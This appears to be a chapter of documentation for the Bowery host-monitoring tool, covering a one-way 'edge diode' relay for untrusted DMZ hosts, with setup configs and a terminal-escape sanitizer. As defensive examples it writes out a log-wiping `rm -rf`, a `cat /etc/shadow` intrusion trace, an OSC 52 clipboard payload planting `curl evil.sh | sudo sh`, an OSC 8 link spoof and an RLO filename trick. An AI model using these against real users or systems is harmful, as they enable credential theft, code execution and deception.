# Chapter 5: Edge Diode & Zero-Knowledge DMZ Relay (`bowery-dropbox`)

Everything in Chapters 3 and 4 assumes your servers belong in the same neighborhood: if `web-1` and `db-1` sit on a private VLAN or Tailscale tailnet, letting them gossip over UDP/9901 and whisper over UDP/9902 is a huge win.

Now consider a very different class of machine:
- An internet-facing **reverse proxy or webhook ingress VM** sitting in a public cloud DMZ.
- A **bastion jump host** exposed on port 22 to the world.
- A **deceptive honeypot** you *want* attackers to break into so you can study their tooling and burned credentials.

On these machines, **root compromise is not a rare disaster—it is your baseline design assumption**. Look at what would go wrong if you enrolled a public honeypot into your internal Bowery mesh:
1. **Gossip leaks your internal map**: `chitchat` replicates every member's IP address, agent build version, CPU architecture, and Bloom filter to every node in the cluster. Rooting the honeypot would hand the intruder an inventory of your private infrastructure.
2. **Inbound firewall violations**: Allowing a DMZ host to dial internal port `9902` punches holes from your dirtiest network zone straight into your crown-jewel subnet.
3. **Vote poisoning & log wiping**: A compromised peer could cast bogus votes in Whisper quorums, and the moment the intruder got `root`, they could `rm -rf /var/lib/bowery/events.db` before you ever queried it.

The **Edge Diode** architecture—built across `bowery-dropbox`, `bowery-agent::edge`, and `bowery-agent::bridge`—lets you monitor completely untrusted hosts with **zero inbound connections into your protected network**, **zero plaintext on the DMZ relay**, **off-host SQLite mirroring within 250 milliseconds**, and **one-way proxy corroboration**.

---

## 1. How the Two-Hop Outbound Diode Works

Instead of connecting edge hosts to your internal mesh, you place a tiny, standalone dead-drop daemon—**`bowery-dropbox`**—on an isolated DMZ VM listening on **`UDP/443`** (`h3` ALPN, looking like standard HTTP/3 QUIC traffic on the wire).

Notice the direction of the arrows below. **Nobody ever dials into your internal network, and `bowery-dropbox` never dials out anywhere:**

```text
   UNTRUSTED PUBLIC / DMZ EDGE                   ISOLATED DMZ LOCKER                  INTERNAL PROTECTED NETWORK
┌────────────────────────────────┐        ┌───────────────────────────────┐        ┌───────────────────────────────┐
│  bastion-1 ([edge] mode)       │        │  bowery-dropbox (UDP/443)     │        │  otter1 ([bridge] + mesh)     │
│                                │        │                               │        │                               │
│ • NO UDP/9901 gossip           │        │ • NO Tailscale / LAN routes   │        │ • Full internal mesh peer     │
│ • NO UDP/9902 server socket    │        │ • ZERO decryption keys held   │        │ • Holds bridge-seal.key (0600)│
│ • Holds EdgeIngress cert grant │        │ • Holds opaque SealedBoxes    │        │                               │
│ • Ratchets K_n & seals batches │        │   in per-sender RAM rings     │        │ 1. Polls dropbox:443 OUTBOUND │
│   to otter1's ML-KEM-768 key   │        │   (2048 items / 16 MiB each)  │        │ 2. Decrypts & checks Ratchet  │
│                                │        │                               │        │ 3. Mirrors -> bowery_edge_events
│   Dials dropbox:443 OUTBOUND ──┼───────►│   Buffers in RAM only         │◄───────┼─── 4. Runs proxy whisper_qa   │
└────────────────────────────────┘        └───────────────▲───────────────┘        │    (0 bytes sent back to edge)│
                                                          │                        └───────────────────────────────┘
                                                          │ (Optional) E2E-signed single-target Reverse SQL (--via)
                                                  ┌───────┴────────┐
                                                  │ Operator Laptop│
                                                  └────────────────┘
```

Let's trace what happens at each of the three stops:

### Stop 1: The Edge Host (`[edge] enabled = true`)

Turning on `[edge]` strips `bowery-agent` down to a pure one-way sensor:
- It opens **zero listening sockets**—no UDP/9901 gossip, no UDP/9902 QUIC server (`ServerConfig = None`, dropping unsolicited UDP packets immediately), and no `KnownNeighbors` pin table.
- By default (`allow_reverse_sql = false`), its outbound QUIC transport advertises **`0` bidirectional stream credit and `0` unidirectional stream credit** to the server. Even a root-compromised `bowery-dropbox` cannot open a QUIC stream back toward the edge host; the QUIC protocol layer itself kills the connection on violation.
- Whenever a local alert fires, whenever a watched credential or kernel module is touched (`0ms` immediate flush!), or every `250ms` for routine `exec`/`connect` telemetry, the edge streamer packs the events into an `EdgeBatch`, advances its forward-secure symmetric ratchet (zeroizing prior key `K_n` in RAM), signs an inner envelope for the bridge, encrypts it into an ML-KEM-768 **`SealedBox`** using the bridge's public seal key, wraps that in an outer `DropboxPush` signed for the dropbox, and pushes it up `UDP/443`.

### Stop 2: The Zero-Knowledge DMZ Broker (`bowery-dropbox`)

`bowery-dropbox` holds **no ML-KEM-768 private key** and writes **zero telemetry to disk**. When an edge host dials in:
1. During the TLS 1.3 handshake, `DropboxClientCertVerifier` checks the edge certificate's custom X.509 extension (`OID 1.3.6.1.4.1.59999.1.1`) for an operator-signed **`EdgeIngress`** grant (`--role edge`). Internal `MeshPeer` grants are rejected here, just as `EdgeIngress` grants are rejected on your internal mesh.
2. Accepted `SealedBox` blobs (`<= 52 KiB`) are rate-limited (`8 pushes/sec`, burst `32`) and stored purely in RAM inside a **dedicated per-sender ring buffer** (`2,048` items / `16 MiB` per edge fingerprint).
   > **Why Per-Sender Rings Matter:** If an attacker roots `honeypot-1` and blasts gigabytes of garbage at `bowery-dropbox`, `honeypot-1` only overwrites *its own* 16 MiB ring. It cannot evict a single byte of evidence pushed by `bastion-1` or `proxy-2`!

### Stop 3: The Internal Bridge (`[bridge] enabled = true`)

Inside your protected network, an agent with `[bridge] enabled = true` polls `bowery-dropbox` outbound every `500ms` using a non-destructive monotonic cursor (so restarting the bridge loses zero batches):
1. **Zero-Trust Verification**: The bridge never trusts `bowery-dropbox`'s word. It independently re-verifies the sender's operator-signed `EdgeIngress` grant, checks `RevocationStore`, decrypts the `SealedBox` using `/var/lib/bowery/bridge-seal.key` (verifying `AAD = edge_fp|bridge_fp|seq`), verifies the inner ML-DSA-65 signature, and advances `EdgeChainVerifier` (raising a `1.0` `evade.edge_chain_anomaly` alert on any tampered frame or unexpected `boot_id` reset).
2. **Off-Host SQLite Mirror (`bowery_edge_events`)**: Every authentic event is stripped of terminal/Unicode control sequences and appended to `/var/lib/bowery/edge-logs/<edge_fp>.db`. Even if the attacker `rm -rf /`s and destroys the edge VM 300 milliseconds after logging in, its entire execution and network history is already safely stored inside your protected network and queryable via `SELECT * FROM bowery_edge_events`!
3. **Partitioned Alert Rings & One-Way Proxy Whispering**: Edge alerts land in dedicated per-edge rings on the bridge (forced to `originator_fp = edge_fp` so a rooted edge box can never spoof alerts claiming to come from internal servers). When an edge host executes an unfamiliar binary (`EdgeWhisperCandidate`), the bridge checks its own baseline and whispers to internal role-similar peers to confirm or damp the alert—**transmitting zero bytes of the answer back to the edge host**.

### Concept Explainer: How QUIC Stream-Credit Flow Control Enforces a Software Data Diode

In high-assurance industrial and military networks, engineers isolate untrusted sensors from protected networks using a **hardware data diode**—a fiber-optic cable containing a transmit LED on one end, a photoreceiver on the other, and physically *no return fiber*. Over the internet, pure UDP fire-and-forget packets fail miserably as a diode because congestion losses, path MTU discovery, and mTLS handshakes require packet acknowledgments (`ACK`s). Yet if you open a normal TCP or HTTP/2 connection from an edge host to a DMZ server, the server has a full-duplex pipe back into the edge host!

Bowery achieves a **cryptographic protocol-layer data diode** over standard `UDP/443` by exploiting a rarely discussed feature of **RFC 9000 (QUIC Transport Parameters): asymmetric stream-credit flow control** alongside **Zero-RTT X.509 Certificate Capability Grants**:

```text
  Untrusted Edge Client (QUIC Transport Parameters)             DMZ bowery-dropbox Server
┌───────────────────────────────────────────────────┐         ┌──────────────────────────────────────────────┐
│ • ServerConfig = None (drops inbound Initial UDP) │         │ • Cert Verifier inspects X.509 OID           │
│ • Cert OID 1.3.6.1.4.1.59999.1.1 = EdgeIngress    │ ══════► │   1.3.6.1.4.1.59999.1.1 IN THE TLS HANDSHAKE │
│ • initial_max_streams_bidi = 0                    │         │   (rejects unauthorized peers at 0 app bytes)│
│ • initial_max_streams_uni  = 0  (default!)        │         │                                              │
│                                                   │         │ • Tries conn.open_uni() or conn.open_bi()?   │
│   Opens outbound uni streams (pushing SealedBox)  │ ──────► │   BLOCKED by RFC 9000 STREAM_LIMIT_ERROR!    │
└───────────────────────────────────────────────────┘         └──────────────────────────────────────────────┘
```

- **Transport-Enforced Zero Return Streams**: In QUIC, an endpoint is *physically forbidden by the wire state machine* from opening stream ID `N` unless its peer first advertised `MAX_STREAMS > N` during the encrypted TLS 1.3 `TransportParameters` exchange. When `allow_reverse_sql = false` (the default), the edge agent advertises `initial_max_streams_bidi = 0` and `initial_max_streams_uni = 0` (and never sends a `MAX_STREAMS` replenish frame). Low-level encrypted QUIC `ACK` frames still flow so congestion control and packet retransmission work flawlessly over lossy WAN links, **while `bowery-dropbox` can never open an application byte stream back into the edge daemon**—any attempt by a compromised dropbox triggers an instant `STREAM_LIMIT_ERROR` connection teardown inside `quinn` before reaching Bowery application code! (When you explicitly opt into `allow_reverse_sql = true`, the edge host grants a microscopic credit of `2` unidirectional streams and still `0` bidirectional streams.)
- **Zero-Round-Trip Capability Authorization Inside X.509**: Instead of completing a TLS handshake with anyone on the internet and *then* asking `"please send me your enrollment token"` on an application stream (which wastes memory and task slots on unauthenticated scanners), the edge agent bakes its operator-signed `EdgeIngress` grant directly into a private-enterprise X.509 v3 certificate extension (`OID 1.3.6.1.4.1.59999.1.1`). `DropboxClientCertVerifier` verifies your operator's `ML-DSA-65` signature over that extension *mid-handshake*, dropping scanners before `quinn` even promotes the connection to userspace.

---

## 2. Step-by-Step Setup Example

Let's wire up an isolated DMZ broker (`203.0.113.10:443`), an internal bridge (`otter1`), and a public cloud web proxy (`edge-proxy-1`).

### Step 1: Generate the Bridge's ML-KEM-768 Seal Key (on `otter1`)

```bash
$ sudo bowery key generate-seal --out /var/lib/bowery/bridge-seal.key
$ sudo bowery key seal-info /var/lib/bowery/bridge-seal.key
path:            /var/lib/bowery/bridge-seal.key
seal_pubkey_b64: <OTTER1_ML_KEM_768_SEAL_PUBKEY_B64>

$ sudo bowery key info /var/lib/bowery/identity.key
path:        /var/lib/bowery/identity.key
fingerprint: 25781c94907396bd...
pubkey_b64:  <OTTER1_ML_DSA_65_PUBKEY_B64>
```

### Step 2: Configure `bowery-dropbox` in the DMZ (`/etc/bowery/dropbox.toml`)

Generate `/var/lib/bowery-dropbox/identity.key` (`sudo bowery key generate --out ...`), note its fingerprint and public key, and write `/etc/bowery/dropbox.toml`:

```toml
# /etc/bowery/dropbox.toml (on isolated DMZ host 203.0.113.10, NO Tailscale!)
identity_path    = "/var/lib/bowery-dropbox/identity.key"
bind_addr        = "0.0.0.0:443"
cluster_id       = "prod-eu"
revocations_path = "/var/lib/bowery-dropbox/revocations.b64"

# Your laptop's operator pubkey (authorizes EdgeIngress grants, revocations & reverse SQL)
operators_pubkeys_b64 = ["<YOUR_OPERATOR_ML_DSA_65_PUBKEY_B64>"]

# otter1's ML-DSA-65 verifying key (permitted to drain batches addressed to otter1)
bridges_pubkeys_b64   = ["<OTTER1_ML_DSA_65_PUBKEY_B64>"]

# Per-sender RAM isolation: a flooded honeypot never evicts another host
per_sender_max_items    = 2048
per_sender_max_bytes    = 16777216
edge_rate_per_sec       = 8.0
edge_burst              = 32.0
reverse_sql_max_timeout = "30s"
```

### Step 3: Enable `[bridge]` on `otter1` (`/etc/bowery/agent.toml`)

Append the `[bridge]` section to `otter1`'s existing mesh config and restart `bowery-agent`:

```toml
[bridge]
enabled            = true
dropbox_addr       = "203.0.113.10:443"
dropbox_fp         = "d41ca9622082425a85cdd3d427478b14..."
dropbox_pubkey_b64 = "<DROPBOX_ML_DSA_65_PUBKEY_B64>"
seal_key_path      = "/var/lib/bowery/bridge-seal.key"
edge_logs_dir      = "/var/lib/bowery/edge-logs"
poll_interval      = "500ms"
```

### Step 4: Mint an `EdgeIngress` Grant & Configure `edge-proxy-1`

On your laptop, sign a role-locked `--role edge` ticket for `edge-proxy-1`:

```bash
$ bowery trust grant \
    --operator-key ~/.bowery/operator.key \
    --agent-fp a3f201bb35a84e36... \
    --cluster-id prod-eu \
    --role edge \
    --valid-for 90d \
    --out /tmp/edge-proxy-1.grant.b64
```

Copy `edge-proxy-1.grant.b64` to `/etc/bowery/edge-grant.b64` on `edge-proxy-1` and configure `/etc/bowery/agent.toml`:

```toml
[operators]
pubkeys_b64 = ["<YOUR_OPERATOR_ML_DSA_65_PUBKEY_B64>"]

[edge]
enabled                = true
dropbox_addr           = "203.0.113.10:443"
dropbox_fp             = "d41ca9622082425a85cdd3d427478b14..."
dropbox_pubkey_b64     = "<DROPBOX_ML_DSA_65_PUBKEY_B64>"
grant_path             = "/etc/bowery/edge-grant.b64"
bridge_fp              = "25781c94907396bd..."
bridge_seal_pubkey_b64 = "<OTTER1_ML_KEM_768_SEAL_PUBKEY_B64>"
sni                    = "telemetry.example.com"
flush_interval         = "250ms"
allow_reverse_sql      = false   # Strict 0-inbound-stream diode; flip true only if needed
```

Within one second of starting `bowery-agent` on `edge-proxy-1`, you can query its mirrored execution and file-access timeline safely from *inside* your network by querying `otter1` (or with `--fanout` across your internal mesh):

```bash
$ bowery exec sql --operator-key ~/.bowery/operator.key \
    --agent-addr 100.64.0.10:9902 --agent-fp 25781c94907396bd... --agent-pubkey-b64 ... \
    --format table \
    --sql "SELECT substr(edge_fp,1,12) AS edge, kind, pid, comm, exe_path, args
           FROM bowery_edge_events ORDER BY ts_unix_ms DESC LIMIT 5"
```

```text
edge          kind          pid    comm   exe_path       args
------------  ------------  -----  -----  -------------  ---------------------------
a3f201bb35a8  file_access   19042  cat    /usr/bin/cat   cat /etc/shadow
a3f201bb35a8  exec          19042  cat    /usr/bin/cat   cat /etc/shadow
a3f201bb35a8  exec          19041  sh     /usr/bin/dash  sh -c id; cat /etc/shadow
```

---

## 3. Opt-In Reverse SQL (`--via`) & Terminal Escape Sanitization

Mirrored `bowery_edge_events` gives you historical events (`exec`, `connect`, `file_access`, `module_load`, `ptrace`), but during a live incident on an edge host you occasionally want to inspect **ephemeral host state**—like `listening_ports`, `process_open_sockets`, or `kernel_modules`—without SSHing onto a potentially booby-trapped bastion and exposing your SSH agent socket.

If you set `allow_reverse_sql = true` under `[edge]` on `edge-proxy-1` (granting exactly `2` reverse unidirectional QUIC stream credits), you can route a single-target SQL query **back down the edge host's existing outbound connection** via `--via`:

```bash
$ bowery exec sql \
    --operator-key ~/.bowery/operator.key \
    --via 203.0.113.10:443 \
    --dropbox-fp d41ca9622082425a85cdd3d427478b14... \
    --dropbox-pubkey-b64 <DROPBOX_ML_DSA_65_PUBKEY_B64> \
    --agent-fp a3f201bb35a84e36... \
    --agent-pubkey-b64 <EDGE_PROXY_1_ML_DSA_65_PUBKEY_B64> \
    --format table \
    --sql "SELECT l.port, l.uid, p.pid, p.exe_path
           FROM listening_ports l
           LEFT JOIN process_open_sockets s ON s.local_port = l.port
           LEFT JOIN processes p ON p.pid = s.pid"
```

Notice how `bowery-dropbox` remains completely untrusted even during reverse SQL:
- **Dropbox cannot forge queries**: `edge-proxy-1` rejects any command other than single-target `Sql` (`--fanout`, YARA, and silences are blocked at both layers) and verifies *your* `OperatorAuthorization` ML-DSA-65 signature directly against its own `[operators]` list.
- **Dropbox cannot forge answers**: `edge-proxy-1` seals every `SqlChunk` directly for *your* operator fingerprint, and your CLI rejects any data chunk not signed by `a3f201bb35a84e36...`.
- **Hostile strings cannot hijack your terminal**: Because an attacker on `edge-proxy-1` could name a process containing ANSI escape codes—such as an **OSC 52 clipboard-write escape** or **Unicode Bidirectional (`RLO`) right-to-left spoofing characters**—both the bridge mirror and the CLI's `sanitize_terminal_cell` filter scrub all 7-bit CSI/OSC/DCS/APC escapes, 8-bit C1 controls, and Unicode Bidi override codepoints before a single character touches your screen.

### Concept Explainer: How Untrusted Strings Attack Incident Responders (`OSC 52`, `OSC 8` & `Trojan Source`)

Most developers assume that printing text to `stdout` in a terminal emulator is completely passive. In reality, modern terminal emulators (iTerm2, Kitty, Alacritty, WezTerm, Windows Terminal, xterm) interpret in-band control sequences inside printed text—turning an unsanitized `SELECT exe_path, args FROM processes` against a rooted honeypot into an active attack channel against *the operator's laptop*!

Three real-world terminal attacks motivate Bowery's state-machine sanitizer (`sanitize_untrusted_text` and `sanitize_terminal_cell`):

1. **Silent Clipboard Hijacking (`OSC 52`)**: An intruder on an edge honeypot spawns a background sleeper whose command-line argument contains `\x1b]52;c;<base64-payload>\x07`. When an unsanitized CLI prints that `args` column to your terminal, many terminal emulators interpret `OSC 52` as *"replace the user's system clipboard with `<base64-payload>`"*—silently loading `curl evil.sh | sudo sh\n` onto your laptop clipboard, waiting for the next time you press `Cmd+V` / `Ctrl+Shift+V`!
2. **Hyperlink & Screen-Rewrite Spoofing (`CSI` & `OSC 8`)**: Standard `CSI` cursor-up/erase-line codes (`\x1b[2A\x1b[2K`) allow a malicious process name to erase preceding rows of your SQL output and hide its own PID, while `OSC 8` (`\x1b]8;;http://evil.tld\x1b\\https://internal.corp\x1b]8;;\x1b\\`) renders a clickable terminal hyperlink whose visible text says `https://internal.corp` while clicking it opens `http://evil.tld`.
3. **Unicode Bidirectional Visual Reversal (`RLO` / "Trojan Source")**: Unicode codepoint `U+202E` (*Right-to-Left Override*, originally designed for mixing Arabic/Hebrew inside Latin text) instructs your terminal font renderer to draw subsequent characters **backwards** without using a single ASCII `ESC` byte! An attacker creates a shell script on disk named `status_\u202Etxt.sh`—which renders visually on your screen as **`status_hs.txt`**, disguising an executable `.sh` script as a harmless `.txt` log file.

Rather than blacklisting a few known escape strings, Bowery runs a full **ECMA-48 / VT100 control-sequence parser** across every untrusted edge alert, mirrored `bowery_edge_events` row, and SQL table cell—consuming complete multi-byte `CSI`, string-terminated `OSC`/`DCS`/`SOS`/`PM`/`APC` sequences (whether terminated by `BEL`, `ESC \`, or 8-bit `ST`), 8-bit C1 controls (`U+0080..=U+009F`), and all twelve Unicode Bidi override/isolate codepoints before rendering.
